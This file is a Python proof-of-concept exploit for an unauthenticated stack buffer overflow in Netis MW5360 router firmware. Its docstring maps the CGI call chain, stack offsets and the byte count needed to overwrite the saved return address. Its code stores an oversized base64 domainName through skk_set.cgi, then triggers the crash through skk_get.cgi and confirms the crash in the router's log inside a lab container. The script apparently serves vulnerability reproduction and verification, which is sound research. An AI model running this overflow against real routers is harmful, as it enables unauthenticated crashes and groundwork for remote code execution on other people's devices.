#!/usr/bin/env python3
"""VULN-mw5360-24 — Netis Systems MW5360 V1.0.1.7563 stack buffer overflow in
loop_getTbl() via Base64encode of the `domainName` MIB value (CWE-121).

Trigger chain (all unauthenticated, default factory MIB):

  set:  POST /cgi-bin/skk_set.cgi  ddns_set=add&domainName=<base64(300 bytes)>
        -> skk_set (0x419790) -> loop_set (0x4193b4) over CGI_SET_FUNC_MAP
           (0x43b2a0) -> setTblList (0x41653c) -> loop_setTbl (0x41552c), which
           base64-decodes the value and stores 300 bytes into the `domainName`
           MIB field (offset from the descriptor table at 0x43d5d8).
  get:  GET /cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState
        -> skk_get (0x413720) prints every getter; one of them is loop_getTbl
           (0x410f28), reached with a0 = descriptor table 0x43d5d8, a1 = pMib
           (0x43b8e0), a2 = name list that includes "domainName".

loop_getTbl (0x410f28), frame 0x1d0, saved $ra at $fp+0x1cc:

    memset($fp+0x40, 0, 0x100)                        0x410f48..0x410f5c
    Base64encode($fp+0x40, pMib + entry->offset, len) 0x4116b8  <-- unbounded
    printf("\"%s\":\"%s\",", name, $fp+0x40)

The destination $fp+0x40 is a fixed 0x100-byte stack buffer.  Base64encode
(libapmib.so, 0x195b8) encodes the entire source string with a 4/3 expansion
and writes a trailing NUL, with no destination-size check.  $fp+0x40 to the
saved $ra is 0x1cc - 0x40 = 0x18c = 396 bytes, so a source of >= 297 bytes
(>= 396 base64 chars) overwrites the saved $ra and the frame's saved $s0/$fp.

The descriptor's `domainName` MIB field accepts a 300-byte value (verified:
the setter returns ["SUCCESS"]), which encodes to 400 base64 chars.

Observed result of the trigger:
  * the trigger skk_set.cgi returns HTTP 200 ["SUCCESS"] (the setter itself
    does not overflow; it only stores the 300 bytes);
  * the following skk_get.cgi returns HTTP 200 with a TRUNCATED body (a few
    thousand bytes, cut in the middle of the base64 value) instead of the full
    ~18.8 KB routerState dump;
  * /var/log/boa.log gains "./skk_get.cgi(segv_handler+0x40)[0x4071d0]" —
    the binary's own segv_handler caught the SIGSEGV;
  * boa itself stays alive (GET /login.html -> 200).

Checks in this PoC (all must hold for PASS):
  1. baseline: boa.log has no segv_handler line;
  2. unauthenticated context: skk_get routerState reports login_flag=0
     (no Cookie ever sent);
  3. control: ddns_set=add & domainName=base64("abcdef") -> ["SUCCESS"],
     the routerState dump contains "domainName":"YWJjZGVm", and no
     segv_handler line is added;
  4. trigger: ddns_set=add & domainName=base64(300 "A") -> ["SUCCESS"];
  5. trigger: the following routerState GET is truncated (body shorter than
     the baseline dump), i.e. the CGI died printing the getter;
  6. trigger: boa.log gains a "./skk_get.cgi(segv_handler+0x40)[0x4071d0]"
     line;
  7. boa is still serving /login.html.

Observation of /var/log/boa.log uses `docker exec` on the lab container found
through the published port (lab-only helper).

Usage:
    python3 poc/vuln-mw5360-24-stkof-loopgettbl-domainname.py --target http://127.0.0.1:56245
    REPRO_NONCE=RV-... python3 poc/vuln-mw5360-24-stkof-loopgettbl-domainname.py --target 127.0.0.1 --port 56245
"""
import argparse
import base64
import json
import os
import re
import subprocess
import sys
import traceback
import urllib.error
import urllib.parse
import urllib.request

SKKSET = "/cgi-bin/skk_set.cgi"
STATE_QUERY = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState"
SEGV_MARK = "skk_get.cgi(segv_handler"
OVE_N = 300


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def http_request(url, method="GET", headers=None, data=None, timeout=10):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, f"<request failed: {e}>"


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def find_container(port):
    """Lab helper: find the docker container whose published port is `port`."""
    try:
        r = subprocess.run(["docker", "ps", "--format", "{{.Names}} {{.Ports}}"],
                           capture_output=True, text=True, timeout=10)
    except Exception as e:
        return None, f"docker ps failed: {e}"
    for line in r.stdout.splitlines():
        if f":{port}->" in line:
            return line.split()[0], "ok"
    return None, "no container publishes that port"


def dexe(container, sh):
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "sh", "-c", sh],
                           capture_output=True, timeout=15)
        return r.returncode, ((r.stdout or b"") + (r.stderr or b"")).decode("utf-8", "replace")
    except Exception as e:
        return 1, f"docker exec failed: {e}"


def boa_log(container):
    _, out = dexe(container, "cat /var/log/boa.log 2>/dev/null")
    return out


def set_domain(base, value, timeout=10):
    data = urllib.parse.urlencode({"ddns_set": "add", "domainName": value}).encode()
    return http_request(f"{base}{SKKSET}", method="POST",
                        headers={"Content-Type": "application/x-www-form-urlencoded"},
                        data=data, timeout=timeout)


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print(f"REPRO_VERDICT: {verdict} {evidence}")
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host:port or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--container", default=None, help="lab docker container name (auto-detected)")
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = f"http://{host}:{port}"
    print(f"target={base} nonce={nonce() or '-'}")

    container = args.container
    if not container:
        container, why = find_container(port)
        if container is None:
            print(f"[FAIL] find container for port {port}: {why}")
            finish("UNVERIFIED", f"cannot locate lab container publishing port {port}: {why}")
    print(f"container={container}")

    checks = Checks()

    # --- 1. baseline ---------------------------------------------------------
    log0 = boa_log(container)
    n0 = log0.count("segv_handler")
    checks.add("baseline: boa.log has no segv_handler line", n0 == 0, f"segv_count={n0}")

    # --- 2. unauthenticated context + baseline dump --------------------------
    st, body0 = http_request(f"{base}{STATE_QUERY}")
    m = re.search(r'"login_flag"\s*:\s*"([^"]+)"', body0)
    lf = m.group(1) if m else "?"
    base_len = len(body0)
    checks.add("unauthenticated context: skk_get routerState login_flag=0 (no cookie sent)",
               st == 200 and lf == "0", f"HTTP {st} login_flag={lf} bytes={base_len}")

    # --- 3. control: short domainName -> SUCCESS, echoed back, no crash ------
    ctl = base64.b64encode(b"abcdef").decode()
    st, body = set_domain(base, ctl)
    checks.add("control: ddns_set=add & domainName=base64('abcdef') -> [\"SUCCESS\"]",
               st == 200 and '"SUCCESS"' in body, f"HTTP {st} body={body[:80]!r}")
    st, body1 = http_request(f"{base}{STATE_QUERY}")
    checks.add("control: routerState dump contains \"domainName\":\"YWJjZGVm\" and keeps baseline size",
               st == 200 and '"domainName":"YWJjZGVm"' in body1 and len(body1) == base_len,
               f"HTTP {st} bytes={len(body1)} (baseline {base_len})")
    log1 = boa_log(container)
    n1 = log1.count("segv_handler")
    checks.add("control: short domainName adds no segv_handler to boa.log", n1 == n0,
               f"segv_count {n0}->{n1}")

    # --- 4. trigger: store 300-byte domainName --------------------------------
    big = base64.b64encode(b"A" * OVE_N).decode()
    st, body = set_domain(base, big, timeout=15)
    checks.add("trigger: ddns_set=add & domainName=base64(300 bytes) -> [\"SUCCESS\"]",
               st == 200 and '"SUCCESS"' in body, f"HTTP {st} body={body[:80]!r}")

    # --- 5. trigger: next routerState dump is truncated ----------------------
    st, body2 = http_request(f"{base}{STATE_QUERY}", timeout=15)
    tail = body2[-60:].replace("\n", " ")
    checks.add("trigger: routerState GET returns a truncated body (CGI dies mid-dump)",
               st == 200 and len(body2) < base_len and not body2.rstrip().endswith("}"),
               f"HTTP {st} bytes={len(body2)} (baseline {base_len}) tail={tail!r}")

    # --- 6. trigger evidence: segv_handler line ------------------------------
    log2 = boa_log(container)
    n2 = log2.count("segv_handler")
    tail = " | ".join([l for l in log2.splitlines() if l.strip()][-2:])
    checks.add("trigger: boa.log records skk_get.cgi segv_handler (SIGSEGV)",
               n2 > n1 and SEGV_MARK in log2, f"segv_count {n1}->{n2} tail={tail[:200]}")

    # --- 7. boa is still alive ------------------------------------------------
    st, _ = http_request(f"{base}/login.html")
    checks.add("boa still serving /login.html (only the CGI dies)", st == 200, f"HTTP {st}")

    if args.json:
        print(json.dumps({"checks": checks.items, "container": container},
                         ensure_ascii=False, indent=2))

    ev = ("unauthenticated POST /cgi-bin/skk_set.cgi ddns_set=add&domainName=<base64 of 300 'A'> "
          "stored a 300-byte domainName; the next GET /cgi-bin/skk_get.cgi?app=routerState returned "
          f"HTTP 200 truncated body {len(body2)} bytes (baseline {base_len}), boa.log gained "
          f"'./skk_get.cgi(segv_handler+0x40)[0x4071d0]' (segv {n1}->{n2}); control domainName="
          f"base64('abcdef') echoed back with no segv; login_flag={lf}")
    finish("PASS" if checks.all_ok else "FAIL", ev)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", f"PoC 异常: {type(e).__name__}: {e}")
